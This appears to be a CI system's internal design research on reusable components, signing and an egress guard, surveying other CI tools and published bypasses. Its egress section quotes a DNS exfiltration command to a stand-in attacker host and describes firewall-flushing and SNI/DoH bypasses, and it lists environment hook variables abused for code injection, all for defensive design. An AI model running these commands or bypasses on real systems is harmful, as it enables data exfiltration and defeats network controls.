# Components: prior art, incidents, and what Kiln takes from them

Research for components (KIL-96), 2026-11-26 and 2026-11-27. The open choices at the end were decided with the user on 2026-11-27 (below); the design and its three phases are in [docs/design/components.md](../design/components.md). Kiln's current design is ADR-0004 (no GitHub actions), ADR-0005 (core primitives, first-party components, data presets), ADR-0006 (components) and [pipeline-format.md](../design/pipeline-format.md), sections 7 and 10.

Claims are from vendor docs unless marked. Incident numbers come from vendor write-ups that often disagree with each other; where only a secondary source backs a claim, it says so.

## Decided 2026-11-27

The user decided the open choices (numbers refer to the list at the end):

| Choice | Decision |
|---|---|
| Phases | **C1** the contract and local components; **C2** publishing, `kiln.lock`, trust and the first-party set; **C3** templates and the egress guard |
| 1. Run modes | `runs: container` (the default) and `runs: job`, declared in the manifest. `wasm` is a spike later |
| 2. Who may use `runs: job` | First-party `kiln/*`, the org's own namespace and local paths. A third-party component needs a policy entry |
| 3. Sources | OCI and local paths. No git |
| 4. Inputs | An env var, a file per input in `$KILN_INPUTS` and `$KILN_INPUTS.json`. Never pasted into script text |
| 5. Exports | Declared in the manifest and checked when the pipeline compiles. Only components export |
| 6. `env:` on `uses:` | Allowed, except on steps whose secrets are released because of which component they run |
| 7. Cooldown | **3 days** for third-party versions, 0 for first-party and the org's own |
| 8. Signing | Keyless from known issuers and org keys |
| 9. Nesting | None. Templates compose |
| 11. Credentials from auth components | Present only during the steps granted that secret |
| 13. Guards | `kiln/egress-guard` in C3 |
| 10, 12, 14, 15 | Later: the `wasm` spike, required templates, root on VM-per-job pools, required guards (with environments in milestone 4) |

Also decided:
- **A local `runs: container` component names a prebuilt image.** Building a local Dockerfile is a backlog issue.
- **Component policy is set in the server's TOML,** which seeds a per-org row in Postgres. It moves to the org config repo with KIL-44.
- **Runners fetch component artifacts from the server,** which resolves, verifies and caches them by digest. Images for `runs: container` are pulled by digest.

## C1 deep-dive (2026-11-27)

Before building C1, more research online on the concepts it needs. Each finding and what it changed:

| Finding | What C1 does |
|---|---|
| **GitHub refuses only `NODE_OPTIONS` in `GITHUB_ENV`.** The runner's `_setEnvBlockList` holds that one name ([FileCommandManager.cs](https://github.com/actions/runner/blob/main/src/Runner.Worker/FileCommandManager.cs), [changelog](https://github.blog/changelog/2023-10-05-github-actions-node_options-is-now-restricted-from-github_env/)). `LD_PRELOAD` written there still loads an attacker's library into every later step ([GHSL-2024-255](https://securitylab.github.com/advisories/GHSL-2024-255_docker-mailserver), [Synacktiv](https://synacktiv.com/publications/github-actions-exploitation-repo-jacking-and-environment-manipulation)). | Hook variables (`LD_*`, `DYLD_*`, `BASH_ENV`, `ENV`, `NODE_OPTIONS`, `PYTHONSTARTUP`, `PERL5OPT`, `RUBYOPT`, `JAVA_TOOL_OPTIONS`, `GIT_SSH_COMMAND`, …) can never be exported, even when declared |
| **`GITHUB_ENV` is `NAME=value` or a `NAME<<DELIM` heredoc**, with no escaping, so a value containing its delimiter ends early. GitLab Functions write JSON lines `{"name", "value"}` ([docs](https://docs.gitlab.com/ci/functions/)) | JSON lines, with no delimiter to collide with |
| **Exports are read after the step,** so they reach later steps only (runner source) | Same |
| **The runner builds a container job's PATH from `docker inspect` plus `GITHUB_PATH`.** On an image that sets no PATH (openSUSE), `sh` is no longer found. The issue was closed unfixed ([actions/runner#3210](https://github.com/actions/runner/issues/3210)) | The base is the container's own `$PATH`, read once, with Docker's default PATH when it's empty |
| **GitHub's `post-if` defaults to `always()`,** and status functions see the job's status ([metadata syntax](https://docs.github.com/en/actions/reference/workflows-and-actions/metadata-syntax)). GitLab's `after_script` runs on cancel since 17.0 with its own timeout (5 minutes), but must fit inside the job's timeout, and can be skipped when a cancel hits a slow shutdown ([GitLab docs](https://docs.gitlab.com/ee/ci/yaml/script.html), [#437789](https://gitlab.com/gitlab-org/gitlab/-/issues/437789), [runner#39657](https://gitlab.com/gitlab-org/gitlab-runner/-/work_items/39657)) | `post:` runs if its step started, beyond the job's timeout, with a 5-minute timeout of its own. A timeout stops only the running step, so the container is still there |
| **GitHub's Docker actions must run as root** ([Dockerfile support](https://docs.github.com/en/actions/reference/workflows-and-actions/dockerfile-support)), leaving root-owned files that break later jobs on self-hosted runners ([Xebia](https://xebia.com/blog/cleaning-up-files-changed-by-a-github-action-that-runs-in-a-container)). Tekton lets a StepAction set `runAsUser` | `runs: container` runs as the job's step user; `user: root` opts into root |
| **GitHub doesn't enforce `required` inputs.** `INPUT_<NAME>` keeps hyphens, which bash can't read. Woodpecker maps `-` to `_`, and sends maps and lists as JSON ([Woodpecker](https://woodpecker-ci.org/docs/usage/plugins/creating-plugins)). Tekton forbids params in scripts (env only), and step results are allowed only in env, command and args ([Tekton](https://tekton.dev/docs/pipelines/stepactions/)) | Required inputs are enforced when the pipeline compiles. Input names are identifiers. Lists arrive as JSON. Nothing is pasted into script text |
| **`steps.<id>.outcome` is the result before `continue-on-error`,** and `conclusion` the result after it | `steps.<id>.result` is taken before `allow_failure`, and works in `env:`, `with:` and `if:` |
| **Tools that read credentials from the environment:** npm expands `${VAR}` in `.npmrc` ([npm](https://docs.npmjs.com/cli/v11/configuring-npm/npmrc/)); pnpm does so only in `~/.npmrc` since v10.34 ([pnpm](https://pnpm.io/blog/2026/06/11/env-variables-in-repository-npmrc)); Maven reads `${env.X}` ([settings](https://maven.apache.org/settings)). Docker's `config.json` has no interpolation, and `DOCKER_CONFIG` must be a writable directory ([config-json(5)](https://man.archlinux.org/man/docker-config-json.5.en)) | Teach the env-reference pattern, and also build secret-tied file exports: a writable copy, only during granted steps |
| **Which user runs host jobs:** Buildkite's deb and rpm packages run the agent as a `buildkite-agent` system user, with home `/var/lib/buildkite-agent` ([Buildkite](https://buildkite.com/docs/agent/ubuntu)). GitLab Runner runs shell jobs as `gitlab-runner` ([GitLab](https://docs.gitlab.com/runner/executors/shell/)). GitHub runs them as the user who configured the runner (`svc.sh install USERNAME`) | Credential files go to `~` as the tools expect, only during granted steps, and an existing file is put back afterwards. Host runners should get a dedicated user (`kiln runner install`, a backlog issue) |
| **Buildkite's plugin-tester runs BATS with stubs** in a container ([Buildkite](https://buildkite.com/docs/plugins/writing)) | `kiln component test` runs the manifest's `examples:` through the real engine; no stubs |
| **GitHub downloads every action in "Set up job",** before the first step ([actions/checkout#814](https://github.com/actions/checkout/issues/814)) | Components are copied when the job starts, so a step can't change one that runs later |

## C2 deep-dive (2026-11-27)

Before planning C2, more research online on the libraries, registries and the cooldown clock. Each finding and what C2 does:

| Finding | What C2 does |
|---|---|
| **`oci-client` 0.18** (Apache-2.0, reqwest 0.13 with rustls) has `list_tags` (paged with `n`/`last`), `fetch_manifest_digest`, `pull_manifest_raw`, `push_manifest_raw` (any media type), `push_manifest_list`, streamed `pull_blob_stream` and `push_blob_stream`. `OciImageManifest` has `subject` and `artifact_type`. `pull_referrers` falls back to the referrers tag schema (`sha256-<hex>`) on a 404 ([docs.rs](https://docs.rs/oci-client/latest/oci_client/struct.Client.html)) | The resolver is built on it. The CLI can use it too (Apache-2.0) |
| **GHCR has no referrers API** (secondary sources: [an advisory, Feb 2026](https://git.stella-ops.org/stella-ops.org/git.stella-ops.org/src/branch/main/docs-archived/product/advisories/2026-02-19-oci-referrers-api-registry-compatibility.md), [aws/containers-roadmap#2783](https://github.com/aws/containers-roadmap/issues/2783)). The spec makes the pushing client keep the fallback tag index when a registry doesn't answer a push with `OCI-Subject` ([distribution spec](https://github.com/opencontainers/distribution-spec/blob/main/spec.md)). Cosign 3 stores its new bundle format only as a referrer ([cosign](https://github.com/sigstore/cosign/blob/main/specs/BUNDLE_SPEC.md)) | `publish` pushes the bundle as a referrer and, when the registry doesn't take `subject`, updates the fallback tag index too. Reading uses `pull_referrers` |
| **sigstore-rust 0.17** (Nov 2026, Apache-2.0, aws-lc-rs, already in Kiln's tree): `sigstore-verify` checks v0.1–0.3 bundles, Rekor inclusion proofs, checkpoints and SETs, RFC 3161 timestamps, with `VerificationPolicy` (identity + issuer) or a public-key policy; `TrustedRoot` from JSON (offline) or TUF. `sigstore-sign` signs keyless (Fulcio, ambient CI tokens). No signing with a long-lived key was found ([repo](https://github.com/sigstore/sigstore-rust), [docs.rs](https://docs.rs/sigstore-verify/latest/sigstore_verify/)). The older `sigstore` crate calls itself experimental. Oxide's unrelated `sigstore-verify` doesn't check the log | Verify with `sigstore-verify`. Key signing in `kiln component publish` builds the bundle itself (P-256, a message signature, a public-key hint), with no log entry |
| **OCI has no trusted push time.** `org.opencontainers.image.created` is set by the publisher, so it can be backdated. Renovate's `minimumReleaseAge` takes Docker Hub's `tag_last_pushed` and has nothing for GHCR, ECR or Quay; since v42 a version without a timestamp waits forever ([Renovate](https://docs.renovatebot.com/key-concepts/minimum-release-age/), [discussion](https://github.com/renovatebot/renovate/discussions/38143)). npm, pnpm and uv use the registry's own upload time | Age is the time from the verified signature (Rekor's integrated time under its SET, or an RFC 3161 timestamp). Without one (key signatures), it's when this server first saw the digest. Never the annotation (decided with the user) |
| **Rekor's integrated time comes from Rekor's clock** and, in Rekor v1, isn't part of the Merkle tree; it's signed by the SET. Rekor v2 uses a separate timestamp authority instead ([Sigstore](https://docs.sigstore.dev/verifying/timestamps/)) | Good enough for a 3-day cooldown. The log's time is taken only from a verified bundle |
| **GitLab resolves partial versions** (`@1`, `@1.4`) to the highest matching release and `~latest` to the highest; pre-releases only when written in full ([GitLab](https://docs.gitlab.com/ci/components/)) | `@v1`, `@v1.4`, `@v1.4.2` (the `v` optional) resolve to the highest exact semver tag in range; floating tags in the registry are ignored. The tag-move alarm watches exact-version tags only |
| **Short names:** GitHub assumes github.com for `owner/repo@ref`; Docker assumes docker.io (the typosquatting pattern); GitLab and Tekton need a host | Only `kiln/` is built in; org policy can add prefixes (`acme/` → `registry.acme.com/ci`); anything else is a full reference with a host (decided with the user) |
| **Who resolves for the CLI:** `gh actions-lock` resolves through GitHub's API; Renovate and Dagger talk to registries | `kiln components update` and `kiln run` go through the server when logged in (its policy and credentials); without a server, straight to the registry with `~/.docker/config.json`, checking the signer recorded in the lock (decided with the user) |
| **First-party layout:** GitHub's `actions/*` and GitLab's `components/*` are a project each; Tekton's catalog and Dagger's modules are monorepos. Public Fulcio trusts GitHub and GitLab issuers, not Kiln's own OIDC (S6) | `components/` in the Kiln repo, tagged `setup-go/v1.2.0`, published from Kiln's own pipeline and signed with a P-256 project key whose public half is built into Kiln (decided with the user). Rotation takes a Kiln release |
| **zot implements the referrers API; CNCF Distribution 2.x doesn't** ([cosign#3253](https://github.com/sigstore/cosign/issues/3253), [Chainguard](https://www.chainguard.dev/unchained/building-towards-oci-v1-1-support-in-cosign)) | Tests run a zot container for referrers and a Distribution one for the fallback tag |

## C3 deep-dive: templates (2026-11-28)

Before planning C3, more research online on job-level reuse in other CI systems, read from their reference pages. The egress guard is researched separately. Each finding, and what it suggests for Kiln:

| Finding | What it suggests |
|---|---|
| **GitHub reusable workflows:** a job with `uses:` may have only `name`, `uses`, `with`, `secrets`, `strategy`, `needs`, `if`, `concurrency`, `permissions` and `cache-mode`. It has no `runs-on`, `env`, `steps`, `timeout-minutes` or `environment`. Up to 10 levels and 50 workflows per file. Inputs are `boolean`, `number` or `string`; the docs only state that required secrets are enforced. The caller's `env` doesn't reach the called workflow, and outputs are declared twice (`jobs.<id>.outputs`, then `on.workflow_call.outputs`). The called jobs show as `caller / called` in checks (seen in use; not on the reference page) ([reference](https://docs.github.com/en/actions/reference/workflows-and-actions/reusing-workflow-configurations), [how-to](https://docs.github.com/en/actions/how-tos/reuse-automations/reuse-workflows)) | A short allowlist of keys next to `uses:`, so a caller can't reshape the template's jobs |
| **GitHub `secrets: inherit`** passes every secret, including ones the called workflow never declares. Explicit secrets pass one hop only. A called workflow sees the caller's name in `github.workflow`, so a shared `concurrency.group` can cancel the caller | No inherit. The template names the secrets it wants, and the caller maps them |
| **GitLab components** are text: `$[[ inputs.x ]]` is substituted before the YAML is parsed. A whole-value use keeps the input's type; inside a string it's text. The docs give no structural guarantee: they say to use `options`, `regex` or typed inputs, and that `posix_escape` "is not for security purposes". Types: `string`, `number`, `boolean`, `array`; `spec:inputs:rules` (18.7) picks options and defaults conditionally. At most 20 inputs and 150 includes ([inputs](https://docs.gitlab.com/ci/inputs/), [components](https://docs.gitlab.com/ci/components/), [includes](https://docs.gitlab.com/ci/yaml/includes/)) | Confirms the decision to substitute into IR nodes, never into text |
| **GitLab job names and overrides:** a component names its jobs from an input (`"$[[ inputs.job-prefix ]]-scan"`). A job in the including file with the same name is deep-merged onto the included one. Maps merge; arrays such as `script` and `rules` are replaced. Two jobs with the same name silently become one | Kiln shouldn't merge. Name clashes are a compile error, and the caller's key names the jobs |
| **Azure Pipelines templates** are typed: `string`, `number`, `boolean`, `object`, `step`, `stepList`, `job`, `jobList`, `stage`, `stageList`… An `extends` template walks the user's `stepList`, refuses or rewrites script steps, and adds steps before and after (CredScan). The *required template* check on a resource fails a run that doesn't extend the named template. Limits: 100 files, 100 levels of nesting, 20 MB while parsing ([templates](https://learn.microsoft.com/en-us/azure/devops/pipelines/process/templates), [parameters](https://learn.microsoft.com/en-us/azure/devops/pipelines/process/template-parameters), [security](https://learn.microsoft.com/en-us/azure/devops/pipelines/security/templates)) | A `steps` input type is what makes "the platform's template wraps your steps" possible: a template sets up, runs the caller's steps, then scans and publishes. It's also what required templates (milestone 4) build on |
| **CircleCI orb jobs:** parameters are `string`, `boolean`, `integer`, `enum`, `executor`, `steps`, `env_var_name`. Every job invocation accepts `pre-steps` and `post-steps`; no other key of the job can be overridden. `<< parameters.x >>` is spliced as text, also into `run:`. `env_var_name` passes a secret by its *name*, never its value. `circleci config process` prints the expanded config. Versions: exact (recommended), `1.2`, `1`, `volatile` (not recommended) ([reusing config](https://circleci.com/docs/reference/reusing-config/), [best practices](https://circleci.com/docs/orbs/author/orbs-best-practices)) | A `steps` input covers what pre/post-steps do, with the template choosing where they go. Secrets are passed by name, as with `env_var_name` |
| **Buildkite pipeline templates** are static: "they define a fixed set of pipeline steps and don't support variables, parameters, or runtime substitution". Only admins write them, and an org can require one on every pipeline. Enterprise plan only ([docs](https://buildkite.com/docs/pipelines/governance/templates)) | Governance first, reuse second. Kiln's origin on every job gives both |
| **No CVE was found for template inputs** in GitLab or GitHub. The documented risk is text-splicing an input into a script, the same pattern as `${{ github.event.* }}` in `run:` ([Wiz, 2026](https://www.wiz.io/blog/github-actions-security-pwn-request-reckoning)). Kiln already refuses `${{ }}` in `run:` | Inputs reach scripts only through env, as everywhere else in Kiln |

### What Kiln has to build on

- `uses:` and `with:` at job level are reserved in the compiler (`JOB_FUTURE`) and refused.
- Step components already have typed inputs (`string`, `bool`, `int`, `list(string)`), defaults, required checks and CEL in `with:`, all checked when the pipeline compiles. `Files` reads local component trees. The lock and the resolver fetch published ones.
- **Cache presets carry an origin** (`kiln/presets/cache/<name>@builtin`), and `kiln plan --expand` prints it.
- **A job key with a matrix already stands for all its instances** in `needs:`. A template key that expands to several jobs can work the same way.
- **The server compiles before runners fetch.** Step components are fetched when a job runs. A template's YAML is needed when the pipeline compiles. The server therefore has to resolve a template from its digest cache before it compiles, and `kiln plan` without a server has to fetch from the registry.

### Open choices for templates

**Decided 2026-11-28:** the user took the recommendation on all seven.

1. **How many jobs a template makes.**
   - *Others:* GitHub and GitLab: any number. CircleCI: an orb job is one job. Azure: a job template is one or more.
   - *Recommendation:* any number, under `jobs:` in the manifest. A one-job template takes the caller's key as its name. In a template with several jobs, each is `<key>/<job>`, and `needs: [<key>]` means all of them, as with a matrix key. The `/` follows GitHub's `caller / called`.
2. **Which keys a caller may set next to `uses:`.**
   - *Others:* GitHub allows `needs`, `if`, `strategy`, `concurrency`, `permissions` and `secrets`. CircleCI allows `name`, `requires`, `matrix`, `pre-steps` and `post-steps`. GitLab deep-merges anything.
   - *Recommendation:* `needs`, `if`, `matrix`, `with` and `secrets` (the mapping, choice 4). Anything else is the template's business, and the template can expose it as an input. No merging.
3. **A `steps` input type.**
   - *Others:* Azure has `stepList`. CircleCI has `steps`, plus `pre-steps`/`post-steps`. GitHub and GitLab have none.
   - *Recommendation:* yes, in C3: one more input type, `steps`. The template places the steps with `- steps: ${{ inputs.build }}`, which is a structural placeholder, not text. The caller's steps can't use other templates, because there's no nesting. This is what a platform team's "go-service" needs, and what required templates check in milestone 4.
4. **Secrets.**
   - *Others:* GitHub passes secrets explicitly or with `inherit`. CircleCI passes a secret's name (`env_var_name`). GitLab uses CI variables, with no declaration.
   - *Recommendation:* the template's steps grant secrets by the template's own names. The caller maps them to its secrets (`secrets: {npm: NPM_PUBLISH}`), and an unmapped name is a compile error. No `inherit`. The org's release rules apply to the caller's names, as today.
5. **Nesting.**
   - *Others:* GitHub allows 10 levels, Azure 100, and GitLab allows it but discourages it.
   - *Recommendation:* templates use step components but not other templates, for now. That matches "no nesting" for step components, keeps the lock and the origins flat, and can be lifted later.
6. **Structural conditionals.**
   - *Others:* Azure's `${{ if }}` and `${{ each }}` change the shape at compile time. GitLab has `spec:inputs:rules`. GitHub has none.
   - *Recommendation:* none. A template varies through `if:` on jobs and steps (CEL, constant inputs fold when the pipeline compiles) and through `steps` inputs. `kiln plan --expand` then shows the same jobs for every caller.
7. **Where a template's manifest lives.**
   - *Others:* GitLab uses `templates/<name>.yml` or `templates/<name>/template.yml`. GitHub uses `.github/workflows/<file>`.
   - *Recommendation:* the same `component.yaml`, with `jobs:` in place of `runs:`. A manifest with both is an error. It's locked, published and signed exactly as a step component, so C2's code covers it.

## C3 deep-dive: the egress guard (2026-11-28)

Before planning C3, more research on egress filtering: published bypasses of harden-runner and BullFrog, how sandbox products filter by domain, Docker's nftables backend. It also includes two experiments on this machine (Docker 29.9.2 with the iptables backend, kernel 7.0). The harden-runner section under Prior art describes how it installs itself. This section is about what gets past it.

### Experiments (2026-11-28)

- **nftables works inside a container that has `CAP_ADD NET_ADMIN`,** in that container's own network namespace. A table, a drop-policy chain and a set with timeouts load without any host setup.
- **The design in section 10 doesn't hold with `docker: true`.** With `docker: true`, the job runs in the network namespace of a *privileged* dind sidecar. A peer container started there with `--network container:<job> --privileged` ran `nft flush ruleset` and removed the guard's rules. Any step can start such a container through the job's own Docker daemon (`docker run --privileged --network host`, where "host" is dind's namespace, which is the job's). A guard with `NET_ADMIN` *in the job's namespace* therefore stops nothing once `docker: true` is on.
- **A guard as the job's gateway holds.**
  - Setup:
    - the job sits on its own `--internal` Docker network;
    - the guard is on that network and on an outgoing one;
    - a one-off helper sets the job's default route to the guard;
    - the guard forwards and masquerades, and filters in its own `forward` chain.
  - Results:
    - an allowed IP connected;
    - an unlisted one was dropped (the guard's counter went up);
    - a privileged peer in the job's namespace flushed the job's rules, then pointed the default route at the bridge address: both times it was still blocked.

  The rules live in the guard's namespace, which nothing in the job can reach.
- **Not checked:** whether the job can reach services on the *host* through the internal network's bridge address. The test needed a listener on the host, which wasn't allowed here. Docker's `com.docker.network.bridge.inhibit_ipv4` option creates the bridge with no host address. Check it while building.

### Findings

| Finding | What it suggests |
|---|---|
| **harden-runner, DNS over TCP** (CVE-2026-32946) and **DoH through an allowed resolver** (CVE-2026-32947). `dig <data>.attacker.com @8.8.8.8 +tcp` leaked data, and so did a base64url DNS query sent to `dns.google/dns-query`. Its dashboard showed 0 destinations, or only github.com. Fixed in 2.16.0 (community tier), reported Dec 2025, published Mar 2026 ([blog](https://devansh.bearblog.dev/harden-runner-bypass/), [GHSA-46g3](https://github.com/advisories/GHSA-46g3-37rh-v698), [GHSA-g699](https://github.com/step-security/harden-runner/security/advisories/GHSA-g699-3x6g-wm3g)) | The guard must be the only resolver the job can reach (a gateway gives that), and in block mode it answers only for allowed names. A query for any other name never leaves the guard, so subdomain exfiltration through a public resolver has nowhere to go. Known DoH endpoints in `allow:` get a warning |
| **BullFrog, shared IP:** once an allowed name resolves, its IP goes into an nftables allow set and "any traffic to that IP is permitted". Another virtual host on the same IP (a CDN, Cloudflare, CloudFront) is then reachable with a different `Host` header. The author calls it "a fundamental design flaw" of IP allowlists, unfixed ([blog](https://devansh.bearblog.dev/virtual-hosting-bypass/)) | IP sets alone aren't enough on shared infrastructure. On port 443, the guard checks the TLS SNI against the allowlist; on port 80, the `Host` header |
| **BullFrog, DNS over TCP pipelining:** only the first DNS message in a TCP segment was checked, so a second query carried the data. Unfixed at disclosure ([blog](https://devansh.bearblog.dev/bullfrog-dns-pipelining/)). The BullFrog README says root "can be used to bypass egress filtering entirely", and that container jobs aren't supported | Parse every message, or better, answer DNS from the guard and never forward the job's packets. Kiln's steps never have root on the machine |
| **Sandbox products filter by SNI and Host.** E2B: Host on 80, SNI on 443, other ports by CIDR only, QUIC not filterable, and allowing a domain allows all traffic to 8.8.8.8 ([E2B](https://docs.e2b.dev/network/internet-access)). Vercel: SNI, with TLS terminated only for rules that rewrite; it says outright that "a client inside the sandbox can send an allowlisted hostname as the SNI while sending a different hostname in the HTTP Host header", and that literal IPs or a custom resolver get around SNI filtering on allowed ranges ([Vercel](https://vercel.com/docs/sandbox/concepts/firewall)). Wildcards: `*.example.com` matches subdomains but not the apex (Vercel); Depot's version includes the apex ([Depot](https://depot.dev/docs/network-policies)) | SNI plus IP sets is what the industry ships. **Domain fronting** (the right SNI, another tenant's `Host`) and **ECH** (the SNI is hidden) are limits no filter fixes without intercepting TLS. Write them down as limits rather than pretend otherwise. Block UDP 443, so QUIC falls back to TCP and the SNI can be read |
| **Cilium's `toFQDNs`** proxies DNS and allows the IPs from answers. Programs reuse IPs after the TTL, so Cilium keeps them for at least `--tofqdns-min-ttl` (default 3600 s). dnsmasq's `nftset=` does the same into an nftables set; its maintainer advises a set timeout above dnsmasq's `max-cache-ttl` ([Cilium](https://pkg.go.dev/github.com/cilium/cilium/pkg/fqdn), [OpenWrt](https://openwrt.org/docs/guide-user/firewall/filtering_traffic_at_ip_addresses_by_dns)) | IPs learnt from DNS stay in the set for the whole job: jobs are short, and dropping a live connection mid-download is worse than keeping an address |
| **Docker 29's nftables backend is experimental,** has no `DOCKER-USER` chain, and Docker says users should keep to tables of their own. An `accept` in one table doesn't override a `drop` in another ([Docker](https://docs.docker.com/engine/network/firewall-nftables/)). This machine runs the iptables backend | The guard keeps its rules in its own namespace and its own table, never Docker's, so the runner host's backend doesn't matter. The guard image needs only the kernel's `nf_tables`, which is loaded here |
| **GitHub is previewing a native egress firewall** for hosted Linux runners (Oct 2026; StepSecurity's post, and roadmap [#821](https://github.com/github/roadmap/issues/821)). Its mechanism isn't documented yet. Depot, Namespace and Vercel sell domain allowlists | Egress allowlists are becoming expected. Kiln's version is declared in the pipeline, per job, with a per-step report |

### What changes in the design (section 10)

- **A guard is the job's gateway, not a peer in its namespace.**
  - The job gets an internal network of its own, with the guard as its default route and its DNS.
  - The guard has `NET_ADMIN` in *its own* namespace only.
  - `docker: true` is covered without asking dind for anything: dind's containers sit behind the job's namespace, so their traffic also leaves through the guard. Dind's pulls of images do too, so registries must be allowed.
- **It fails closed by construction.**
  - If the guard dies, the job has no route out.
  - The job's first step waits until the guard reports ready, as services do with `ready:`.
- **Services keep sharing the job's namespace.** Their traffic to each other stays on loopback; their traffic outward goes through the guard like the job's.
- **The runner pulls the job's `image:` with its own daemon,** outside the guard.

### Open choices for the egress guard

**Decided 2026-11-28:** the user took the recommendation on all eight.

1. **Topology.**
   - *Others:* harden-runner and BullFrog filter on the VM, as root. E2B and Vercel filter outside the sandbox.
   - *Recommendation:* the gateway, as tested: the job is behind the guard on an internal network. It holds with `docker: true`, and a privileged step can't touch it.
2. **What block mode checks.**
   - *Others:* BullFrog uses only IP sets from DNS answers (shared-IP bypass). E2B and Vercel use SNI and Host plus CIDR. Intercepting TLS is the only fix for fronting (MITRE T1090.004).
   - *Recommendation:* IP sets from the guard's own DNS answers, plus the SNI on TCP 443 and `Host` on 80, checked against the name the address was resolved for. UDP 443 is refused, so QUIC falls back. Other ports are by IP set only. No TLS interception. Fronting and ECH are written down as limits.
3. **DNS.**
   - *Others:* harden-runner forwarded queries to upstream resolvers. Cilium and dnsmasq answer, then fill the set.
   - *Recommendation:* the guard is the job's only resolver and resolves upstream itself. In block mode a name that isn't allowed gets `REFUSED`, so it never leaves the guard. In audit mode every name resolves and is recorded. Answers stay in the set for the job's lifetime.
4. **How the guard is built.**
   - *Options:*
     - dnsmasq with `nftset=` (needs a libnftables build), `nft`, and a small SNI proxy;
     - one Rust binary (`hickory-proto` for DNS, netlink for nftables: Mullvad's `nftnl` crate is MIT/Apache; check licences);
     - CoreDNS plus a plugin.
   - *Recommendation:* one Rust binary in the Kiln repo, in a distroless image, published as `kiln/egress-guard`. The SNI and Host check and the per-step report are custom either way, and one process avoids keeping three in step.
5. **Which hosts are allowed.**
   - *Others:* harden-runner allows GitHub's own hosts by default. E2B always allows its resolver. Depot always allows its own hosts.
   - *Recommendation:* the union of the job's `allow:` and the `network:` lists of its components; nothing implicit, since the runner talks to Kiln from outside the job. Add data presets for common groups, in the style of the cache presets (`docker-hub`, `github`, `npm`, `pypi`, `crates`, `go`), so `allow: [preset: npm]` says what it means. Wildcards: `*.example.com` matches subdomains only, as at Vercel; the apex is listed separately.
6. **The per-step report.**
   - *Others:* harden-runner attributes connections to steps. E2B and Vercel don't.
   - *Recommendation:* the guard writes JSON lines (time, name, address, port, SNI, verdict) to a volume. After the job, the runner matches them to the steps' start and end times. Steps in a job run one at a time, so time is enough, and services' traffic shows as "during step N". It's shown by `kiln run`, `kiln view` and the API, and in audit mode it ends with a ready-to-paste `allow:` list.
7. **What a blocked connection sees.**
   - *Others:* E2B accepts first, so blocked connections can look successful.
   - *Recommendation:* reject (TCP reset, ICMP unreachable), so the tool fails fast, and the report names the host. Block mode's failure message points to the report.
8. **What a guard may ask for.**
   - *Recommendation:* a single `needs: { gateway: true }` in the manifest replaces `capabilities: [NET_ADMIN]` and `dns: true`. Only first-party guards may ask for it, unless policy names others. A job has at most one gateway guard. Other guards, which watch without routing, come later.

## Kiln today

- `uses:` and `with:` are reserved keys in the compiler (`crates/kiln-pipeline/src/compile.rs`, `JOB_FUTURE` and `STEP_FUTURE`) and are refused. Nothing resolves or runs a component.
- What components would build on is there:
  - **Typed step outputs**, one file per value in `$KILN_OUTPUTS`, type-checked when the pipeline compiles (section 15).
  - **Per-step secret grants**, as files in `$KILN_SECRETS`, masked in logs (section 16, secrets S1–S3).
  - **The step cache**, content-addressed, which skips a step on a hit.
  - **Values reach scripts only through env vars**: `${{ }}` isn't allowed in `run:` (section 3).
  - **The cache presets** are built in with the origin `kiln/presets/cache/<name>@builtin`, waiting to move to `kiln-components`.
- **What's designed** (ADR-0006, section 10):
  - step components are an OCI image plus a typed `component.yaml` (`inputs`, `outputs`, `needs: {secrets, network, identity}`, `cache`, `post:`);
  - template components are typed YAML expanded at compile time;
  - both are published to any OCI registry, pinned by digest in `kiln.lock`, and signed with Sigstore;
  - there's no marketplace, and forge calls go through Kiln's API.
- **Two things in the design pull against each other.** "An OCI image" suggests the component runs in a container of its own. "Setup components change the job's own environment" (section 10, item 4) means it runs inside the job. The design doesn't say which one applies when. That's the first thing to settle (choice 1).
- **The secrets research left two notes for components:**
  - steps share one container per job, so a per-step grant limits exposure but doesn't isolate;
  - running granted component steps in a container of their own was moved to "later" ([secrets.md](secrets.md), proposals 19 and 20).
- **Each job already has a private network that the runner controls.** Services join the job's network namespace (ADR-0016), and with `docker: true` the job joins the Docker sidecar's (ADR-0012). A job without either uses the runner's network setting, which can be the host's (`KILN_DOCKER_NETWORK=host`). Proposal 10 (guard components) builds on this.

## Prior art

### GitHub Actions

- **Three kinds of action:**
  - JavaScript actions, run by the runner's bundled Node;
  - Docker container actions, run in their own container with the workspace mounted;
  - composite actions, a list of steps run inside the job.

  Inputs are untyped strings. Outputs are `name=value` lines in `$GITHUB_OUTPUT`.
- **Composite limits:**
  - up to 10 nested composite actions in one workflow, and 4 levels of reusable workflows ([docs](https://docs.github.com/en/enterprise-server@3.13/actions/concepts/workflows-and-actions/avoiding-duplication));
  - a composite action can't declare secrets, so callers pass them in as inputs or env. Secrets then look like any other string.
- **Runtime churn.** Every JavaScript action is tied to the runner's Node version:
  - Node 24 became the default in June 2026, and Node 20 was removed in September 2026, with no opt-out left ([changelog](https://github.blog/changelog/2026-09-24-node-20-is-no-longer-available-in-github-actions/));
  - every JavaScript action had to ship a new major version (`checkout` v4 → v6, `setup-node` v4 → v6). Some abandoned actions have none, so workflows that use them break;
  - Azure Pipelines tasks go through the same thing with `Node16`, `Node20_1` and `Node24` handlers in `task.json`.

  **Lesson:** don't tie components to an interpreter the runner ships.
- **Pinning arrived late and in layers:**
  - **August 2025:** the allowed-actions policy can block actions (`!` entries) and require full commit SHAs. An unpinned action fails the workflow ([changelog](https://github.blog/changelog/2025-08-15-github-actions-policy-now-supports-blocking-and-sha-pinning-actions/)).
  - **Immutable releases**, whose tag and assets can't change, were announced, but no policy requires them (secondary sources).
  - **October 2026:** workflow lockfiles went GA, five years after actions launched ([changelog](https://github.blog/changelog/2026-10-28-github-actions-workflow-lockfiles-are-generally-available/), [docs](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles)).
    - `.github/workflows/actions.lock` is generated by the `gh actions-lock` extension. Each entry records the `ref`, the `commit` that runs, and the source repo's numeric `owner_id` and `repo_id`, which the runner checks at run time.
    - It covers transitive action dependencies.
    - It doesn't cover reusable workflows; those are locked in their own repo. It also doesn't cover Docker images (not mentioned), inputs or the runner image.
    - The locked commit must still be reachable from the recorded tag in the action's repo, or the run is rejected.
    - Dependabot regenerates the entry in the same PR. `--verify` checks the file is current, as a required check.
    - A "Require lockfile" policy works at enterprise, org and repo level, with an Evaluate mode first.
    - GitHub's own caveat: a lockfile "locks the code you reviewed. It does not review it."
